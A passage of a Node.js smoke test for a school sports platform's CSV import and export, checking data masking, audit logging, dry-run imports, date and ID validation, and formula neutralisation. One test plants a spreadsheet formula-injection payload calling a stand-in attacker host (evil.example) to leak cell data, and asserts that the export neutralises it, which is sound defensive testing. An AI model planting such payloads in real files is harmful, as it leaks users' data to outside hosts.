#!/usr/bin/env node
/**
 * CSV in and out — the unglamorous piece between a demo and a season.
 *
 * A school with four hundred boys will not type them in, and will not use a
 * platform they cannot get their data back out of. Both halves are here, and
 * the assertions are almost all about what does NOT happen:
 *
 *   1. AN EXPORT IS AN ORDINARY READ. Same rows, same masked columns, same
 *      access_log entry. A coach's file has no home addresses in it.
 *   2. DRY RUN IS THE DEFAULT, and a file with any error is never committed
 *      even when the caller asks for it.
 *   3. AN IMPORT IS A THOUSAND ORDINARY WRITES. Another school's id is
 *      refused by the same policy that refuses it on the screen.
 *   4. A SPREADSHEET CANNOT EXECUTE THE FILE.
 *
 *   node tools/migrate.mjs --reset --seed
 *   node tools/smoke-csv.mjs
 */
import { sealedNumber, walkKeys } from "./walk-keys.mjs";
import { luhnCheckDigit } from "@scrbrd/policy/sa-id";
import { spawn } from "node:child_process";
import pg from "pg";
import { matchDay } from "@scrbrd/scoring";
import { ownerUrl, appUrl, port } from "./db-url.mjs";

const PORT = port(8835);
const BASE = `http://127.0.0.1:${PORT}`;
const DB = ownerUrl();
const HIL = "11111111-1111-1111-1111-111111111111";
const WES = "22222222-2222-2222-2222-222222222222";

let pass = 0, fail = 0;
const ok = (n, c, d = "") => { if (c) pass++; else { fail++; console.log("  ✗", n, String(d).slice(0, 300)); } };
const group = (t) => console.log("\n" + t);

const server = spawn(process.execPath, ["services/api/server.mjs"], {
  env: { ...process.env, DATABASE_URL: appUrl(), PORT: String(PORT), NODE_ENV: "development",
         ALLOW_DEV_LOGIN: "1", SESSION_SECRET: "smoke-csv-secret", ...walkKeys() },
  stdio: ["ignore", "pipe", "pipe"],
});
const serverErr = [];
server.stderr.on("data", (d) => serverErr.push(d.toString()));

const api = async (path, { method = "GET", token, body } = {}) => {
  const res = await fetch(BASE + path, {
    method,
    headers: { "content-type": "application/json", ...(token ? { authorization: `Bearer ${token}` } : {}) },
    body: body === undefined ? undefined : JSON.stringify(body),
  });
  return { status: res.status, body: await res.json().catch(() => null) };
};
const login = async (email) => (await api("/api/auth/dev-login", {
  method: "POST", body: { email, deviceId: "device-csv" } })).body?.token;

// The raw response, because an export is headers as much as it is a body.
const exportRaw = (resource, token, qs = "") =>
  fetch(`${BASE}/api/export/${resource}${qs}`,
        { headers: token ? { authorization: `Bearer ${token}` } : {} });
const exportCsv = async (resource, token, qs = "") => {
  const r = await exportRaw(resource, token, qs);
  return r.ok ? await r.text() : null;
};
const importCsv = (kind, token, body) =>
  api(`/api/import/${kind}`, { method: "POST", token, body });

const pool = new pg.Pool({ connectionString: DB });
const q = async (t, p) => (await pool.query(t, p)).rows;

try {
  for (let i = 0; i < 60; i++) {
    try { const r = await api("/api/health"); if (r.body?.db === "ok") break; } catch { /* not up */ }
    await new Promise((r) => setTimeout(r, 250));
  }

  const office = await login("registrar@example.invalid");  // player.profile.manage + pii
  const coach  = await login("coach@example.invalid");       // 1XI, no pii
  const medic  = await login("medical@example.invalid");
  const parent = await login("parent@example.invalid");
  const wesAdmin = await login("registrar.wes@example.invalid");

  group("An export is an ordinary read, wearing a filename");
  {
    const r = await exportRaw("players", office);
    ok("it answers", r.status === 200);
    ok("...as a CSV", /text\/csv/.test(r.headers.get("content-type") ?? ""));
    ok("...as a download", /attachment/.test(r.headers.get("content-disposition") ?? ""));
    ok("...with the day in the filename, so two terms' files differ",
       new RegExp(matchDay(new Date()) ?? "no day").test(r.headers.get("content-disposition") ?? ""));
    ok("...and the row count as a header",
       Number(r.headers.get("x-scrbrd-rows")) > 0);
    // The BYTES, not the decoded text. fetch's .text() performs a UTF-8 decode
    // that strips a leading BOM by specification, so reading the string can
    // never see it — the first version of this assertion failed against a file
    // that was correct.
    const bytes = new Uint8Array(await (await exportRaw("players", office)).arrayBuffer());
    ok("a BOM leads it, so Excel reads UTF-8",
       bytes[0] === 0xef && bytes[1] === 0xbb && bytes[2] === 0xbf);
    const csv = await r.text();
    ok("there is a header row", /full_name/.test(csv));
    ok("...and a real player in it", /Botha|Pillay|Whitfield/.test(csv));
    ok("an unauthenticated caller gets nothing",
       [401, 403].includes((await exportRaw("players")).status));
    ok("an unknown resource is a 404", (await exportRaw("nonsense", office)).status === 404);
  }

  group("THE SAME MASKING, because it is the same read");
  {
    // The whole architectural claim. If an export took a fast path straight to
    // the table, this is the assertion that would fail — and the first person
    // to notice would be a coach holding a spreadsheet of every pupil's home
    // address.
    // The birthday is set alongside the number, and the pair is a real one:
    // 110407 IS 2011-04-07, and the check digit is genuine Luhn. The number
    // here used to be invented, which did not matter while nothing read it —
    // and then the export/import round trip at the foot of this walk started
    // refusing the row, because an ID number that disagrees with the birthday
    // beside it is now a refusal rather than two unrelated columns.
    await q(`update player set address = $2, id_number = $3, born = $4 where id = $1`,
            ["aaaaaaaa-0000-0000-0000-000000000005",
             "14 Ridge Road, Hilton", "1104075800085", "2011-04-07"]);
    const asOffice = await exportCsv("players", office);
    const asCoach  = await exportCsv("players", coach);
    // The screen still gives the office what player.pii.read allows...
    const onScreen = await api("/api/read/players", { token: office });
    ok("the office, who holds player.pii.read, reads the address on the screen",
       (onScreen.body?.rows ?? []).some((r) => String(r.address ?? "").startsWith("14 Ridge Road")));
    // ...and the FILE drops every masked column, for every reader alike: the
    // roster as a bus list, not the office's record of a child.
    ok("THE OFFICE'S FILE HAS NO ADDRESS IN IT", !asOffice.includes("14 Ridge Road"));
    ok("...and no identity number", !asOffice.includes("1104075800085"));
    ok("...and no birthday", !asOffice.includes("2011-04-07"));
    const header = asOffice.replace(/^\uFEFF/, "").split(/\r?\n/)[0].split(",");
    ok("...nor the masked columns' names in its header",
       !["address", "guardian", "id_number", "born", "fitness", "hometown", "height", "weight"].some((c) => header.includes(c)));
    ok("THE COACH'S FILE HAS NO ADDRESS IN IT", !asCoach.includes("14 Ridge Road"));
    ok("...and no identity number", !asCoach.includes("1104075800085"));
    ok("...but does have the roster they may see", /Pillay|Botha/.test(asCoach));
    // A module's read is not a file at all: the training calendar is read on
    // its screen, and refused as a file whether its module is on or off.
    const cal = await exportRaw("training", coach);
    ok("the training calendar does not leave as a file",
       cal.status === 403 && (await cal.json().catch(() => null))?.error === "not_exported");
    ok("...though the coach reads it on the screen", (await api("/api/read/training", { token: coach })).status === 200);
  }

  group("A restricted read is logged, whether it is a screen or a file");
  {
    const before = (await q(`select count(*)::int c from access_log`))[0].c;
    await exportCsv("players", office);
    const after = (await q(`select count(*)::int c from access_log`))[0].c;
    // An export is a disclosure. If it were not logged, the way to read four
    // hundred children's records without a trace would be to download them.
    ok("the export left an entry", after > before);
    ok("...naming the resource",
       (await q(`select resource from access_log order by occurred_at desc limit 1`))[0].resource === "players");
  }

  group("The roster file is the roster keepers' (Kameel, 22 Oct)");
  {
    // player.roster.read or player.profile.manage at the school: the office
    // and the coach hold one; a parent, a pupil, the scorer and the physio
    // read the squad on the screen and get no file, refused before the read.
    const scorer = await login("scorer@example.invalid");
    const pupil  = await login("pillay@example.invalid");
    const logged = async () => (await q(`select count(*)::int c from access_log where resource = 'players'`))[0].c;
    const before = await logged();
    for (const [who, tok] of [["a parent", parent], ["a pupil", pupil], ["the scorer, who keeps no roster", scorer],
                              ["the physio, who keeps no roster", medic]]) {
      const e = await exportRaw("players", tok);
      const body = await e.json().catch(() => null);
      ok(`${who} is refused the roster file`, e.status === 403 && body?.error === "not_exported");
    }
    ok("...before anything was read, so nothing was logged", (await logged()) === before);
    ok("the scorer still reads the squad on the screen", (await api("/api/read/players", { token: scorer })).status === 200);
    ok("the office and the coach still get theirs",
       (await exportRaw("players", office)).status === 200 && (await exportRaw("players", coach)).status === 200);
  }

  group("A child's health, conduct, family and figures never leave as a file");
  {
    // packages/policy/src/exports.mjs: only the roster (without its masked
    // columns) and the fixtures
    // leave. Each of these is read on its screen by the reader asked here,
    // and refused as a file, before anything is read.
    const dso = await login("dso@example.invalid");
    const logged = async () => (await q(`select count(*)::int c from access_log`))[0].c;
    const before = await logged();
    for (const [r, tok, who] of [["injuries", medic, "the medic"], ["injury_worklist", medic, "the medic"],
                                 ["emergency_contacts", office, "the office"], ["child_links", office, "the office"],
                                 ["users", office, "the office"], ["accounts", office, "the office"],
                                 ["disciplinary_records", dso, "the DSO"], ["availability", coach, "the coach"],
                                 ["career", coach, "the coach"], ["bowling_breaches", coach, "the coach"],
                                 ["consents", parent, "a parent"], ["honours", coach, "the coach"]]) {
      const e = await exportRaw(r, tok, r === "child_links" ? "?playerId=aaaaaaaa-0000-0000-0000-000000000005" : "");
      const body = await e.json().catch(() => null);
      ok(`${r} is refused as a file to ${who}`, e.status === 403 && body?.error === "not_exported");
    }
    ok("...refused before the read, so nothing was read to refuse it", (await logged()) === before);
    ok("the fixtures still leave", (await exportRaw("matches", coach)).status === 200);
    ok("...and the league table does not", (await exportRaw("league", coach)).status === 403);
  }

  group("A cell is a program, and the file must be safe to open");
  {
    // Excel, Numbers and LibreOffice all evaluate a cell beginning = + - or @.
    // In the name, because the roster file carries no masked column (the
    // hometown this walk used to plant it in no longer leaves as a file).
    const [{ full_name: realName }] = await q(`select full_name from player where id = $1`,
                                              ["aaaaaaaa-0000-0000-0000-000000000005"]);
    await q(`update player set full_name = $2 where id = $1`,
            ["aaaaaaaa-0000-0000-0000-000000000005",
             '=HYPERLINK("http://evil.example/?"&A1,"click")']);
    const csv = await exportCsv("players", office);
    ok("the formula is in the file, as text", csv.includes("HYPERLINK"));
    // THE ASSERTION. Not "no formula" — a neutralised one, with the leading
    // apostrophe every spreadsheet reads as "this is text".
    ok("...neutralised with a leading apostrophe", /'=HYPERLINK/.test(csv));
    ok("...and it is not a live formula", !/(^|,)=HYPERLINK/m.test(csv));
    await q(`update player set full_name = $2 where id = $1`,
            ["aaaaaaaa-0000-0000-0000-000000000005", realName]);
  }

  group("A template is given, not documented");
  {
    const r = await fetch(`${BASE}/api/import/players/template`);
    ok("the template downloads", r.status === 200);
    const t = await r.text();
    ok("...with the columns to fill in", /full_name,team_code/.test(t));
    // An empty template teaches nothing about the date format, which is the
    // field schools get wrong.
    ok("...and an example row showing the date format", /2011-04-07/.test(t));
    ok("an unknown kind is a 404",
       (await fetch(`${BASE}/api/import/nonsense/template`)).status === 404);
  }

  group("Dry run is the default");
  {
    const csv = "full_name,team_code,born\nNew Boy One,U15A,2011-04-07\nNew Boy Two,U15A,2011-06-01\n";
    const dry = await importCsv("players", office, { csv, schoolId: HIL });
    ok("a clean file validates", dry.status === 200 && dry.body?.clean === true);
    ok("...and says what it would insert", dry.body?.wouldInsert === 2);
    ok("...and that it committed nothing", dry.body?.committed === false);
    // THE POINT. Nothing was written by a validation pass.
    ok("NOTHING WAS WRITTEN",
       (await q(`select count(*)::int c from player where full_name like 'New Boy%'`))[0].c === 0);

    // A year that does not fit the side is a second look at Check, never a refusal.
    const odd = await importCsv("players", office, { csv: "full_name;team_code;born\r\nNew Boy Odd;U15A;2021/05/03\r\n", schoolId: HIL });
    ok("a birth year that does not fit the side: clean, with a warning on its line", odd.body?.clean === true && odd.body?.wouldInsert === 1
       && odd.body?.warnings?.length === 1 && odd.body.warnings[0].line === 2 && odd.body.warnings[0].column === "born" && /young for the U15A/.test(odd.body.warnings[0].message));

    const done = await importCsv("players", office, { csv, schoolId: HIL, commit: true });
    ok("committing writes them", done.body?.committed === true && done.body?.inserted === 2);
    ok("...and they are there",
       (await q(`select count(*)::int c from player where full_name like 'New Boy%'`))[0].c === 2);
    ok("...with the fields as given",
       (await q(`select born, team_code from player where full_name = 'New Boy One'`))[0].team_code === "U15A");

    // Re-running the same file updates rather than duplicates: a school WILL
    // send the corrected version of the same spreadsheet.
    const again = await importCsv("players", office, { csv, schoolId: HIL, commit: true });
    ok("re-running the file updates rather than duplicates", again.body?.updated === 2);
    ok("...and adds nobody", again.body?.inserted === 0);
    ok("...so the count is unchanged",
       (await q(`select count(*)::int c from player where full_name like 'New Boy%'`))[0].c === 2);

    // db/203: a file finds a boy by his name, so it can correct only its
    // capitals. His own sign-in follows, on record, and he is sent no notice.
    const [own] = await q(`insert into app_user (school_id, email, name, role, player_id)
       select school_id, 'newboy.two@example.invalid', full_name, 'player', id from player where full_name = 'New Boy Two' returning id`);
    const caps = await importCsv("players", office, { csv: "full_name,team_code,different_boy\nNEW Boy Two,U15A,no\n", schoolId: HIL, commit: true });
    ok("a file that corrects a boy's capitals corrects his own sign-in's, on record", caps.body?.updated === 1
       && (await q(`select name from app_user where id = $1`, [own.id]))[0].name === "NEW Boy Two"
       && (await q(`select count(*)::int c from account_name_change where user_id = $1 and notice_id is null`, [own.id]))[0].c === 1, JSON.stringify(caps.body));
    ok("...and sends him no notice", (await q(`select count(*)::int c from notification where recipient_id = $1`, [own.id]))[0].c === 0);
    await importCsv("players", office, { csv: "full_name,team_code,different_boy\nNew Boy Two,U15A,no\n", schoolId: HIL, commit: true });
    await q(`delete from app_user where id = $1`, [own.id]);

    // A blank cell means "not in this file", never "delete this".
    await importCsv("players", office, {
      csv: "full_name,team_code,different_boy\nNew Boy One,,no\n", schoolId: HIL, commit: true });
    ok("a blank cell does not erase what was there",
       (await q(`select team_code from player where full_name = 'New Boy One'`))[0].team_code === "U15A");
  }

  group("A boy's first side is dated: the season's start, or the file's day (db/117, Kameel 22 Oct)");
  {
    const membership = async (name) => (await q(
      `select m.team_code, m.joined_on::text j, m.left_on::text l from team_membership m join player p on p.id = m.player_id
        where p.full_name = $1 order by m.joined_on, m.left_on nulls last, m.id`, [name]))
      .map((r) => `${r.team_code}:${r.j}..${r.l ?? ""}`).join(" ");
    const [{ season, today, ago }] = await q(
      `select s.starts_on::text season, sa_today()::text today,
              -- A day inside this season (the floor below) that is not its start, the default: a month ago, or in January today.
              (case when sa_today() - 30 > s.starts_on then sa_today() - 30 else sa_today() end)::text ago
         from season_for(sa_today(), 'school') s`);
    ok("a new boy imported with no date joined his side on the season's start",
       (await membership("New Boy One")) === `U15A:${season}..`, await membership("New Boy One"));

    const dated = await importCsv("players", office, {
      csv: `full_name,team_code,born,joined_on\nDated Boy,U15A,2011-04-07,${ago}\n`, schoolId: HIL, commit: true });
    ok("a new boy with a date in the file", dated.body?.committed === true && dated.body?.inserted === 1, JSON.stringify(dated.body));
    ok("...joined his side on that day", (await membership("Dated Boy")) === `U15A:${ago}..`, await membership("Dated Boy"));

    const moved = await importCsv("players", office, {
      csv: "full_name,team_code,different_boy\nNew Boy Two,U16A,no\n", schoolId: HIL, commit: true });
    ok("a boy on the books moved by the file with no date", moved.body?.committed === true && moved.body?.updated === 1);
    ok("...moves today, as before",
       (await membership("New Boy Two")) === `U15A:${season}..${today} U16A:${today}..`, await membership("New Boy Two"));

    const ahead = await importCsv("players", office, {
      csv: "full_name,team_code,born,joined_on\nFuture Boy,U15A,2011-04-07,2099-01-01\n", schoolId: HIL, commit: true });
    ok("a joined_on still to come is refused on its line, and nothing is written",
       ahead.body?.committed === false && (ahead.body?.errors ?? []).some((e) => e.line === 2 && /still to come/.test(e.message))
       && (await q(`select count(*)::int c from player where full_name = 'Future Boy'`))[0].c === 0, JSON.stringify(ahead.body));
    // Kameel, 22 October 2026: no earlier than this season's start.
    const [{ before }] = await q(`select (s.starts_on - 1)::text before from season_for(sa_today(), 'school') s`);
    const early = await importCsv("players", office, {
      csv: `full_name,team_code,born,joined_on\nEarly Boy,U15A,2011-04-07,${before}\n`, schoolId: HIL, commit: true });
    ok("a joined_on before this season's start is refused on its line, naming the day and the floor",
       early.body?.committed === false
       && (early.body?.errors ?? []).some((e) => e.line === 2 && e.message.includes(before) && e.message.includes(season)
                                              && /earliest day a membership may begin/.test(e.message))
       && (await q(`select count(*)::int c from player where full_name = 'Early Boy'`))[0].c === 0, JSON.stringify(early.body));
    const badDay = await importCsv("players", office, {
      csv: "full_name,team_code,born,joined_on\nWrong Day Boy,U15A,2011-04-07,01/02/2026\n", schoolId: HIL });
    ok("...and a day/month date is not guessed",
       (badDay.body?.errors ?? []).some((e) => e.column === "joined_on"), JSON.stringify(badDay.body));
  }

  group("Every mistake at once, with the line numbers from their spreadsheet");
  {
    const messy =
      "full_name,team_code,born,squad_no\n" +
      "Good Boy,U15A,2011-04-07,7\n" +          // line 2
      ",U15A,2011-04-07,8\n" +                  // line 3 — no name
      "Bad Date,U15A,07/04/2011,9\n" +          // line 4 — ambiguous
      "Bad Number,U15A,2011-04-07,0\n" +        // line 5 — out of range
      "Bad Real,U15A,2011-02-30,10\n";          // line 6 — not a real date
    const r = await importCsv("players", office, { csv: messy, schoolId: HIL });
    ok("the report comes back", r.status === 200);
    ok("...not clean", r.body?.clean === false);
    ok("...with four errors, all at once", r.body?.errors?.length === 4);
    const at = (n) => r.body.errors.find((e) => e.line === n);
    ok("line 3 says the name is required", /required/.test(at(3)?.message ?? ""));
    // The one that matters: 07/04/2011 is 7 April here and 4 July in the
    // United States, and a silent guess puts a boy in the wrong age group.
    ok("line 4 REFUSES the ambiguous date rather than guessing",
       /ambiguous/.test(at(4)?.message ?? ""));
    ok("line 5 names the range", /at least 1/.test(at(5)?.message ?? ""));
    ok("line 6 says the date is not real", /not a real date/.test(at(6)?.message ?? ""));

    // A FILE WITH ANY ERROR IS NEVER COMMITTED, even when asked. Not even the
    // good row.
    const forced = await importCsv("players", office, { csv: messy, schoolId: HIL, commit: true });
    ok("commit is refused while any row is bad", forced.body?.committed === false);
    ok("...and even the good row was not written",
       (await q(`select count(*)::int c from player where full_name = 'Good Boy'`))[0].c === 0);
  }

  group("An import is a thousand ordinary writes");
  {
    const csv = "full_name,team_code,born\nSomebody Else,1XI,2011-05-04\n";
    // The same policy that refuses them on the screen.
    const cross = await importCsv("players", wesAdmin, { csv, schoolId: HIL, commit: true });
    ok("another school's office cannot import into this one",
       cross.status === 403 || cross.body?.committed === false);
    ok("...and nothing landed",
       (await q(`select count(*)::int c from player
                  where full_name = 'Somebody Else' and school_id = $1`, [HIL]))[0].c === 0);
    ok("a coach cannot import at all",
       (await importCsv("players", coach, { csv, schoolId: HIL, commit: true })).body?.committed !== true);
    ok("nor a parent",
       (await importCsv("players", parent, { csv, schoolId: HIL, commit: true })).body?.committed !== true);
    ok("...and the refusal is reported per row, not as a crash",
       Array.isArray((await importCsv("players", coach, { csv, schoolId: HIL })).body?.errors));
    ok("their own school is fine",
       (await importCsv("players", wesAdmin, { csv, schoolId: WES, commit: true }))
         .body?.committed === true);
  }

  group("The file has to be a file, and the school has to be named");
  {
    ok("no csv is refused",
       (await importCsv("players", office, { schoolId: HIL })).status === 400);
    ok("no school is refused",
       (await importCsv("players", office, { csv: "full_name\nA\n" })).status === 400);
    ok("an unknown kind is a 404",
       (await importCsv("nonsense", office, { csv: "a\n1\n", schoolId: HIL })).status === 404);
    ok("a file with no name column fails once, not per row",
       (await importCsv("players", office, { csv: "team_code\n1XI\n", schoolId: HIL }))
         .body?.errors?.length === 1);
    // Not an error: a school's export carries fifty columns and we want ten.
    const extra = await importCsv("players", office, {
      csv: "full_name,house,nickname,born\nExtra Cols,Founders,Bots,2011-06-09\n", schoolId: HIL });
    ok("unused columns are reported, not rejected",
       extra.body?.clean === true && extra.body?.unknownColumns?.length === 2);
  }

  group("Two boys with one name is refused, not guessed");
  {
    // Deliberately NOT a unique constraint on the name — two boys called
    // A Botha at one school is unusual and it happens, and a schema forbidding
    // it would make the second unenterable by any route. So the import says it
    // cannot tell them apart, and the person reading the file could not either.
    // Different birthdays, which is how a school actually tells two boys of
    // one name apart — and which the import still cannot use, because it
    // matches on the name and the file carries one row.
    await q(`insert into player (school_id, full_name, team_code, fitness, born)
             values ($1,'Twin Name','U15A','fit','2011-02-03'),
                    ($1,'Twin Name','U15B','fit','2011-09-14')`, [HIL]);
    const r = await importCsv("players", office, {
      csv: "full_name,team_code\nTwin Name,1XI\n", schoolId: HIL, commit: true });
    ok("the row is refused", r.body?.committed === false);
    ok("...saying it cannot tell them apart",
       /cannot tell them apart/.test(r.body?.errors?.[0]?.message ?? ""));
    ok("...and neither was changed",
       (await q(`select count(*)::int c from player
                  where full_name = 'Twin Name' and team_code = '1XI'`))[0].c === 0);
  }

  group("A boy with no date of birth does not get onto the roster");
  {
    // The rule the guardian work made necessary: a link cannot be given an end
    // date without a birthday, so guardian_link_establish() refuses one — and
    // a boy imported without a birthday is a boy whose family can never be
    // given access. The office would find that out weeks later, from a parent.
    //
    // This is the path that matters most, because it is the one that creates
    // four hundred rows at a time.
    const bare = await importCsv("players", office, {
      csv: "full_name,team_code\nNo Birthday,U15A\n", schoolId: HIL, commit: true });
    ok("a new player with neither birthday nor ID number is refused",
       bare.body?.committed === false);
    ok("...naming the column the office has to fill",
       bare.body?.errors?.[0]?.column === "born");
    ok("...in words, not a reason code",
       /date of birth is required/i.test(bare.body?.errors?.[0]?.message ?? ""));
    ok("...and nothing landed",
       (await q(`select count(*)::int c from player where full_name = 'No Birthday'`))[0].c === 0);

    // The ID number alone is enough: its first six digits ARE the birthday, and
    // asking a school to type both is asking for the same fact twice.
    const byId = await importCsv("players", office, {
      csv: "full_name,team_code,id_number\nFrom Id,U15A,1104075700087\n", schoolId: HIL, commit: true });
    ok("an ID number alone is enough", byId.body?.committed === true, JSON.stringify(byId.body));
    ok("...and the birthday is read out of it",
       (await q(`select to_char(born,'YYYY-MM-DD') b from player where full_name = 'From Id'`))[0].b
         === "2011-04-07");

    // Two different birthdays for one child is not a column to pick between.
    const clash = await importCsv("players", office, {
      csv: "full_name,team_code,born,id_number\nClashing,U15A,2012-01-01,1104075700087\n",
      schoolId: HIL, commit: true });
    ok("a birthday that disagrees with the ID number is refused",
       clash.body?.committed === false && clash.body?.errors?.[0]?.column === "id_number");

    // db/232 (IDENTITY_NUMBERS §2): a failed check digit is refused on its line, and
    // a number another boy has is too, whatever the file calls him.
    const wrong = await importCsv("players", office, {
      csv: "full_name,team_code,id_number\nCheck Digit,U15A,1104075800089\nNot From Id,U15A,1104075700087\n",
      schoolId: HIL, commit: true });
    ok("a number that fails its own check digit is refused on its line",
       wrong.body?.committed === false && wrong.body?.errors?.[0]?.line === 2 && /One digit looks wrong/.test(wrong.body?.errors?.[0]?.message ?? ""), JSON.stringify(wrong.body?.errors));
    ok("...and one another boy has, with who has it",
       wrong.body?.errors?.[1]?.line === 3 && /already on the roster: From Id, U15A/.test(wrong.body?.errors?.[1]?.message ?? ""), JSON.stringify(wrong.body?.errors));
    const two = await importCsv("players", office, {
      csv: "full_name,team_code,born,id_number,id_kind,id_country\nPass One,U15A,2011-04-08,WALK12345,passport,ZW\nPass Two,U15A,2011-04-09,walk-12345,passport,ZW\n",
      schoolId: HIL, commit: true });
    ok("one number on two lines is refused on the second", two.body?.errors?.length === 1 && two.body.errors[0].line === 3 && /on two lines/.test(two.body.errors[0].message), JSON.stringify(two.body?.errors));
    ok("no number in what the import answers", !/1104075800089|1104075700087|WALK12345/i.test(JSON.stringify([wrong.body, two.body])));

    // AND A FILE THAT CARRIES ONLY NAMES IS STILL A LEGITIMATE FILE, for boys
    // already on the books. The update coalesces, so re-sending a team sheet
    // must not be refused for birthdays somebody typed in last term.
    const again = await importCsv("players", office, {
      csv: "full_name,team_code,different_boy\nFrom Id,1XI,no\n", schoolId: HIL, commit: true });
    const alone = await importCsv("players", office, {
      csv: "full_name,team_code\nFrom Id,2XI\n", schoolId: HIL, commit: true });
    ok("his name alone is held: the line names his side and asks for a date of birth or the same boy",
       alone.body?.committed === false && /already at the school \(1XI\)/.test(alone.body?.errors?.[0]?.message ?? "")
         && /put no in different_boy if it is the same boy/.test(alone.body?.errors?.[0]?.message ?? "")
         && (await q(`select team_code from player where school_id = $1 and full_name = 'From Id'`, [HIL]))[0].team_code === "1XI", JSON.stringify(alone.body?.errors));
    ok("an existing boy is not re-asked for a birthday he already has",
       again.body?.committed === true && again.body?.updated === 1);
  }

  group("A birthday the file changes is a correction: the office's, against his ID number, recorded (db/172)");
  {
    // Kameel, 20 Nov 2026: "The office corrects it; every change is audited".
    // The import's `born = coalesce($9, born)` used to overwrite a recorded
    // date in silence; now the database's trigger decides each such row.
    const changesOf = async (name) => (await q(
      `select c.how, to_char(c.was,'YYYY-MM-DD') was, to_char(c.became,'YYYY-MM-DD') became, c.by_id
         from player_born_change c join player p on p.id = c.player_id
        where p.school_id = $1 and p.full_name = $2 order by c.at`, [HIL, name]));
    // Changes to a date already on record: since db/173 a first date is a row
    // too (`was` empty), which these checks are not about.
    const changedOf = async (name) => (await changesOf(name)).filter((c) => c.was !== null);
    const bornOf = async (name) => (await q(
      `select to_char(born,'YYYY-MM-DD') b from player where school_id = $1 and full_name = $2`, [HIL, name]))[0]?.b;

    // From Id carries 1104075700087 (above): 2011-04-07 and nothing else.
    const clash = await importCsv("players", office, {
      csv: "full_name,team_code,born\nFrom Id,1XI,2011-04-08\n", schoolId: HIL, commit: true });
    ok("a date that disagrees with the ID number on his record is refused on its line",
       clash.body?.committed === false && Number(clash.body?.errors?.[0]?.line) === 2 && clash.body?.errors?.[0]?.column === "born"
         // db/232: his number is sealed, so db/172's own rule speaks first: a file never changes a date on record.
         // db/99 §212 (born) proves the sealed number's refusal, through the door that may change one.
         && /already on record is corrected from Edit Profile/.test(clash.body?.errors?.[0]?.message ?? ""), JSON.stringify(clash.body?.errors));
    ok("...and his date stands, with nothing recorded",
       (await bornOf("From Id")) === "2011-04-07" && (await changedOf("From Id")).length === 0);

    // K Dlamini has no ID number on file.
    const was = await bornOf("K Dlamini");
    const to = `${was.slice(0, 8)}${was.slice(8) === "01" ? "02" : "01"}`;
    const director = await login("sarah@example.invalid");   // player.profile.manage, not the office
    // db/176: a date for a boy already on the roster, from anyone but the
    // office, is refused on its line before the database is asked, in one
    // sentence whatever is on his record.
    const ONE = "A date of birth for a boy already on the roster is the school office's to record. Leave born blank on this line, and put no in different_boy.";
    const dry = await importCsv("players", director, {
      csv: `full_name,team_code,born\nK Dlamini,U16B,${to}\n`, schoolId: HIL });
    ok("the director of sport's file that changes his date is refused on its line, on a dry run too",
       dry.body?.committed === false && dry.body?.errors?.[0]?.column === "born"
         && dry.body?.errors?.[0]?.message === ONE, JSON.stringify(dry.body?.errors));
    const byDirector = await importCsv("players", director, {
      csv: `full_name,team_code,born\nK Dlamini,U16B,${to}\n`, schoolId: HIL, commit: true });
    ok("...and committing it changes nothing", byDirector.body?.committed === false && (await bornOf("K Dlamini")) === was);
    // Kameel, 26 Nov 2026 (Q2): a line whose date is the one on his record,
    // as she may read it, passes, so a roster file can be sent again; it
    // writes nothing to his date.
    const changedBefore = (await changedOf("K Dlamini")).length;
    const sameByDirector = await importCsv("players", director, {
      csv: `full_name,team_code,born\nK Dlamini,U16B,${was}\n`, schoolId: HIL, commit: true });
    ok("...while his file carrying the date already on record goes in, so a roster file can be sent again",
       sameByDirector.body?.committed === true && (sameByDirector.body?.errors ?? []).length === 0, JSON.stringify(sameByDirector.body));
    ok("...and writes nothing to his date", (await bornOf("K Dlamini")) === was && (await changedOf("K Dlamini")).length === changedBefore);
    const namesOnly = await importCsv("players", director, {
      csv: "full_name,team_code,different_boy\nK Dlamini,U16B,no\n", schoolId: HIL, commit: true });
    ok("...while his file of names and sides goes in", namesOnly.body?.committed === true, JSON.stringify(namesOnly.body?.errors));

    // Kameel, 25 Nov 2026: a correction carries its reason, which a file
    // cannot give, so a recorded date is corrected on Edit Profile (db/172
    // review B S1). The office's file is refused on the line, in those words.
    const byOffice = await importCsv("players", office, {
      csv: `full_name,team_code,born\nK Dlamini,U16B,${to}\n`, schoolId: HIL, commit: true });
    ok("the office's file changing a recorded date is refused on its line, sent to Edit Profile",
       byOffice.body?.committed === false && byOffice.body?.errors?.[0]?.column === "born"
         && /corrected from Edit Profile, with a reason/.test(byOffice.body?.errors?.[0]?.message ?? ""),
       JSON.stringify(byOffice.body?.errors));
    ok("...and his date stands, with nothing recorded", (await bornOf("K Dlamini")) === was && (await changedOf("K Dlamini")).length === 0);
    const again = await importCsv("players", office, {
      csv: `full_name,team_code,born\nK Dlamini,U16B,${was}\n`, schoolId: HIL, commit: true });
    ok("...while the office's file carrying the date already on record goes in, and records nothing",
       again.body?.committed === true && (await changedOf("K Dlamini")).length === 0, JSON.stringify(again.body?.errors));
    // A new boy's first date is the file's, and since db/173 it is recorded too, `was` empty.
    const newBoy = await importCsv("players", office, {
      csv: "full_name,team_code,born\nFirst Date Boy,U15A,2011-05-05\n", schoolId: HIL, commit: true });
    ok("a new boy's first date goes in from a file", newBoy.body?.committed === true && (await bornOf("First Date Boy")) === "2011-05-05");
    ok("...recorded as the import's, with nothing before it",
       JSON.stringify((await changesOf("First Date Boy")).map((c) => [c.how, c.was, c.became])) === JSON.stringify([["import", null, "2011-05-05"]]),
       JSON.stringify(await changesOf("First Date Boy")));

    // The ID number on file is the office's (db/172 review S1, N1).
    const idOf = async (name) => sealedNumber(q, (await q(`select id from player where school_id = $1 and full_name = $2`, [HIL, name]))[0]?.id);
    const good = (twelve) => `${twelve}${luhnCheckDigit(twelve)}`;
    const other = good("110407599908");
    const dirId = await importCsv("players", director, {
      csv: "full_name,team_code,id_number\nFrom Id,1XI,1104075999084\n", schoolId: HIL });
    ok("the director's file giving an ID number for a boy on the roster is refused, saying nothing of what is on file",
       dirId.body?.committed === false && dirId.body?.errors?.[0]?.column === "id_number"
         && /school office's to record/.test(dirId.body?.errors?.[0]?.message ?? ""), JSON.stringify(dirId.body?.errors));
    const dirNone = await importCsv("players", director, {
      csv: `full_name,team_code,id_number\nK Dlamini,U16B,${was.slice(2, 4)}${was.slice(5, 7)}${was.slice(8, 10)}5000081\n`, schoolId: HIL });
    ok("...and the same words where none is on file",
       dirNone.body?.errors?.[0]?.message === dirId.body?.errors?.[0]?.message, JSON.stringify(dirNone.body?.errors));
    const swap = await importCsv("players", office, {
